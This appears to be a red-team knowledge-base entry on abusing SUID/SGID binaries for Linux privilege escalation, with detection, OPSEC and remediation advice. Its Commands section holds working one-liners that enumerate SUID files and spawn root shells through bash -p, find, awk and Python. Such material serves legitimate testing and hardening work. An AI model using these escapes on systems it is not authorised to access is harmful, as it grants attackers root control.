---
id: PE-SUID-GTFOBINS
title: "SUID/SGID Binary Abuse (GTFOBins)"
category: privilege-escalation
attack: ["T1548.001"]
platforms: ["linux", "macos"]
tags: ["gtfobins", "suid", "setuid", "linux"]
tools: ["find", "gtfobins", "linpeas"]
risk: medium
---
# SUID/SGID Binary Abuse (GTFOBins)

> **ATT&CK:** T1548.001 · **Category:** Privilege Escalation · **Platforms:** linux, macos · **OPSEC risk:** medium

## Overview

Binaries with the SUID/SGID bit set run with the file owner's privileges (often root) regardless of who launches them. When an over-privileged binary exposes a way to execute arbitrary commands, read/write arbitrary files, or spawn a shell, an attacker escalates to that owner. This is one of the first checks on any Linux/Unix engagement and GTFOBins catalogues the exact escape for hundreds of binaries.

## Commands

```bash
# Enumerate all SUID-root binaries on the host.
find / -perm -4000 -type f 2>/dev/null
# Alternative SUID and SGID enumeration syntax.
find / -perm -u=s -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null
# If bash itself is SUID, -p preserves the effective UID and yields a root shell.
/bin/bash -p
# Abuse a SUID find to spawn a privileged shell (GTFOBins).
./find . -exec /bin/sh -p \; -quit
# SUID awk runs an arbitrary command as the owner.
./awk 'BEGIN {system("/bin/sh -p")}'
# If a SUID python/interpreter is present, exec a privileged shell; os must be imported since the code is read from stdin.
echo 'import os; os.execl("/bin/sh","sh","-p")' | ./python3 -
```

## Detection & OPSEC

Enumeration (find) is passive and generates no auth logs. Exploitation spawns a shell/child process with euid=0, which is visible to auditd execve rules (SYSCALL/EXECVE records) and to EDR that tracks UID transitions; a process whose real UID differs from effective UID 0 is a strong signal. Without auditd, default /var/log/auth.log captures little, so this is only moderately noisy on unmonitored hosts. The dropped-shell-from-unexpected-parent pattern (e.g. find spawning sh) is the main detection opportunity.

## Remediation

Baseline and periodically diff the SUID/SGID inventory (find / -perm -4000). Strip the bit from anything not strictly required (chmod u-s <file>) and prefer Linux capabilities over blanket SUID. Mount user-writable and removable filesystems with the nosuid option. Deploy auditd execve rules and alert on effective-UID-0 processes with a non-root real UID, especially shells spawned by non-shell parents.

## References

- https://attack.mitre.org/techniques/T1548/001/
- https://gtfobins.github.io/
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation

